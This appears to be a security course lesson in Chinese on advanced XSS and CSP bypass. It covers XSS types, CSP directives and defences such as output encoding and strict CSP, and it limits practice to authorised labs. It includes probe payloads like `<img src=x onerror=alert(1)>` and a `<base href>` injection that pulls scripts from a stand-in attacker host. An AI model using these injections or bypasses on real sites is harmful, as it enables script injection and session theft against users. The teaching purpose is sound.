---
layout: page
title: "W114：XSS進階與CSP繞過"
---

# W114：XSS進階與CSP繞過

## 一、為什麼要學這個（概念）

跨站腳本（XSS）讓攻擊者在受害者瀏覽器中執行惡意 JavaScript，可竊取 Cookie、模擬使用者操作、竊取頁面敏感資訊或釣魚。W101 已介紹反射型與儲存型 XSS 基礎，本課進階到較難利用的情境與防禦繞過：

1. **DOM 型 XSS**：漏洞完全在客戶端 JavaScript 處理，伺服器未收到惡意輸入，傳統伺服器端過濾無效。常見來源包括 `location.hash`、`document.referrer`、`postMessage` 與不安全的 `innerHTML`/`eval()`。
2. **儲存型 XSS 進階**：惡意腳本儲存在資料庫，並在管理後台、公開留言板等多個頁面回顯，影響範圍更大，且受害者可能是管理員。
3. **Content Security Policy (CSP)**：伺服器透過 `Content-Security-Policy` 標頭限制可執行的腳本來源、內嵌腳本、eval 等。CSP 是防禦 XSS 的重要防線，但設定不當仍可被繞過。
4. **CSP 繞過常見路徑**：允許 `unsafe-inline`、允許惡意 CDN（如某些可上傳 JSONP 的外部腳本）、利用 `base-uri` 與 `<base>` 標籤、利用 AngularJS 等無需外部腳本的框架、透過開放重定向導向攻擊者頁面。
5. **無回顯 XSS**：惡意輸入不直接在當前頁面回顯，而是透過管理員檢查日誌、報表或通知觸發，屬於「自 XSS 轉管理員 XSS」。

學習 XSS 進階與 CSP 繞過的目的，在於理解前端輸入必須經過適當編碼，以及 CSP 僅為縱深防禦，不能取代輸出編碼。所有實驗僅限授權環境，不得在未授權網站上執行惡意腳本。

## 二、實作步驟

以下以一個假想的留言板與管理後台為例，示範進階 XSS 與 CSP 偵測。請僅在授權環境操作，payload 僅使用無害的 `alert(1)` 或 `document.domain`，不竊取真實 Cookie。

### 步驟 1：偵測 XSS 輸入點

找出所有使用者輸入可能回顯到頁面的地方：留言、搜尋關鍵字、使用者名稱、個人簽章、錯誤頁面回傳的參數。針對每個點送入無害測試字串：

`<svg onload=alert(1)>`
`<img src=x onerror=alert(1)>`

觀察瀏覽器是否彈出警視窗，或在原始碼中看到未經編碼的 `<` 與 `>`。使用瀏覽器開發人員工具的 Console 檢查是否有 JavaScript 錯誤。

### 步驟 2：區分 XSS 類型

- **反射型**：輸入直接出現在回應中，需受害者點擊含惡意參數的連結。
- **儲存型**：輸入儲存後，其他使用者瀏覽相同頁面時觸發。
- **DOM 型**：檢查頁面 JavaScript 是否將 `location.hash`、`document.URL` 或 `document.referrer` 直接寫入 `innerHTML`、`document.write`、`eval()`。此類漏洞伺服器回應中可能不見惡意字串，但瀏覽器會執行。

### 步驟 3：檢查 CSP 標頭

使用瀏覽器開發人員工具的 Network 面板，檢查伺服器回應的 `Content-Security-Policy` 標頭。常見指令：

- `script-src`：允許哪些腳本來源。
- `object-src`、`style-src`、`img-src`：其他資源限制。
- `base-uri`：限制 `<base>` 標籤的 `href`。
- 有無 `unsafe-inline`、`unsafe-eval`。

若 `script-src` 只有 `self` 與特定 CDN，且無 `unsafe-inline`，則內嵌 `<script>` 與事件處理屬性（`onerror`）會被瀏覽器封鎖。

### 步驟 4：嘗試 CSP 繞過（概念驗證）

僅在授權環境，嘗試以下常見繞過思路，不提供可直接竊取資料的 exploit：

- 若 CSP 允許 `unsafe-inline`，則 `<script>alert(1)</script>` 可直接執行。
- 若允許某個外部 CDN，且該 CDN 有開放重定向或可上傳任意 JavaScript，可載入攻擊者控制的腳本。
- 若 `base-uri` 未嚴格限制，可透過 `<base href="https://attacker.domain/">` 讓相對路徑腳本載入攻擊者伺服器。
- 若應用使用 AngularJS 與舊版本，可利用 `{ { } }` 樣板語法在無 `unsafe-eval` 下觸發行為。

每次嘗試後，觀察瀏覽器 Console 的 CSP 違規報告，確認哪一條指令被封鎖。

### 步驟 5：修復方案（防禦觀點）

從防禦者角度思考如何封閉 XSS 與 CSP 繞過：

- 輸出編碼：依據上下文對使用者輸入進行 HTML 編碼、JavaScript 編碼、CSS 編碼或 URL 編碼。
- 使用現代前端框架（React、Vue）並預設啟用自動編碼，避免直接操作 `innerHTML`。
- 部署嚴格 CSP：`script-src 'self'`、`object-src 'none'`、`base-uri 'self'`，避免 `unsafe-inline` 與 `unsafe-eval`。
- 使用 `Content-Security-Policy-Report-Only` 先觀察違規報告，再正式強制執行。
- 設定 `HttpOnly` 與 `SameSite` Cookie，降低 XSS 竊取 Session 的影響。

## 三、作業清單

完成本課後，請確認你能獨立做到以下項目：

- [ ] 能找出應用中所有使用者輸入可能回顯到頁面的地方。
- [ ] 能區分反射型、儲存型與 DOM 型 XSS，並知道各自偵測方法。
- [ ] 能檢查伺服器回應的 `Content-Security-Policy` 標頭，理解各項指令意義。
- [ ] 能區分 CSP 允許與封鎖的腳本類型（內嵌、外部、eval）。
- [ ] 了解常見 CSP 繞過思路：unsafe-inline、惡意 CDN、base-uri、AngularJS。
- [ ] 能列出防禦方案：輸出編碼、嚴格 CSP、HttpOnly/SameSite Cookie、避免不安全 DOM 操作。
- [ ] 知道所有 XSS 實驗必須在有授權的環境進行，payload 僅限無害標記，不竊取真實 Cookie。
- [ ] 不提供或使用任何可竊取 Session 或自動釣魚的 exploit 腳本。

## 四、分級提示

<details>
<summary>提示 1（基礎）：為什麼伺服器過濾 `<script>` 仍可能發生 XSS？</summary>

攻擊者可使用事件處理屬性（`onerror`、`onload`）或 `<svg>`、`<body onload=>` 等標籤觸發 JavaScript；DOM 型 XSS 則完全在瀏覽器端處理，伺服器可能根本沒收到惡意輸入。
</details>

<details>
<summary>提示 2（進階）：CSP 下內嵌 `<script>` 為何仍可能執行？</summary>

若 CSP 的 `script-src` 包含 `'unsafe-inline'`，則內嵌腳本與行內事件處理屬性會被瀏覽器允許執行。嚴格 CSP 應移除 `unsafe-inline`，改用外部腳本與 nonce 或 hash 白名單。
</details>

<details>
<summary>提示 3（破題）：CSP 封鎖了外部腳本與內嵌腳本，還能繞過嗎？</summary>

可檢查是否允許受信任但有漏洞的 CDN（JSONP、開放重定向）、`base-uri` 是否寬鬆，或應用是否使用舊版 AngularJS 等可在無外部腳本下觸發的框架。每種繞過都依賴特定 CSP 設定缺陷。
</details>

<details>
<summary>答案參考（不含 Flag/密碼）</summary>

XSS 進階的核心是理解 DOM 型 XSS、儲存型 XSS 影響範圍，以及 CSP 如何限制腳本執行。CSP 繞過依賴設定缺陷（unsafe-inline、惡意 CDN、base-uri、框架行為），而非單一萬用 payload。防禦上應以輸出編碼為主，CSP 作為縱深防禦，並設定 HttpOnly/SameSite Cookie。本課僅提供概念與步驟，不含任何靶機 Flag、密碼或可直接執行的攻擊腳本。
</details>

---

[回中階 Web 課程目錄](../index.html) | [回課程結構](../STRUCTURE.html)
